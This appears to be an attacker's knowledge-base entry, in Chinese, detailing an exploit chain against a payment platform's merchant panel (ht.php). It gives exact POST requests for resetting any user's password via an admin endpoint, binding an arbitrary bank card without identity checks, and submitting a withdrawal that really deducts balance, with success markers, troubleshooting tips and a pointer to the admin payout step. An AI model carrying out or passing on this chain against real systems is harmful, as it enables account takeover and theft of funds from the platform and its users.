# 码商提现链闭环：无四要素自绑任意银行卡 + 提交提现单真实扣减余额

## 前置条件
1. 码商前台会话（ht.php 登录 token）。口令可经 admin 侧 `c=User&a=user_update` 重置为 md5(123456)（见 KB: sanf-ht-php-user-update-admin-reset-any-user-pwd-account-tak）。
2. 支付二级密码（password2），本例同为 123456 的 md5：`<REDACTED>`。

## 步骤

### ① 摸绑卡字段集
GET `https://<目标>/ht.php?c=Finance&a=banklog`（空列表页），页面 JS 暴露 `c=Finance&a=banklog_update` 的字段集。

### ② 自绑任意银行卡（无四要素/无人工审核）
```
POST /ht.php?c=Finance&a=banklog_update
body: item_id=&province_id=110000&city_id=110100&bank_id=1&bank_account=<REDACTED>&bank_realname=虎子&token=<码商token>
```
判据：`{"code":"1","msg":"操作成功"}`；`c=Finance&a=banklog_list` 回显新卡（新 id、uid、银行名、卡号尾号、户名）。
要点：item_id 留空即新增；无短信/实名/归属校验。

### ③ 前台确认
GET `c=Finance&a=balance` 刷新：银行卡下拉出现新卡 option；记录 `has_money`（提现前余额）。

### ④ 提交提现单（真实扣减）
```
POST /ht.php?c=Finance&a=balance_cash
body: blog_id=<新卡id>&money=100&password2=<md5(支付二级密码)>&token=<码商token>
```
判据：`{"code":"1","msg":"提交申请成功，请耐心等待审核"}`；再刷 balance，`has_money` 减少对应金额（本例 106575.48 → 106475.48，-100）。

### ⑤ 终态翻转
提现单进入人工审核队列；打款终态翻转口在 admin 侧 `Finance/cashlog`（历史已有已打款先例）。

## 失败常见原因
- token 失效/未带 → 返回未登录跳转，需重新登录取 token。
- password2 不对 → 回支付密码错误；口令可由 admin user_update 同步重置。
- blog_id 必须为②中回显的真实新卡 id，填错回参数错误。

## 证据
curl 经 127.0.0.1:7890，产物：badd.json / bl2.json / ubal2.html / cash.json / ubal3.html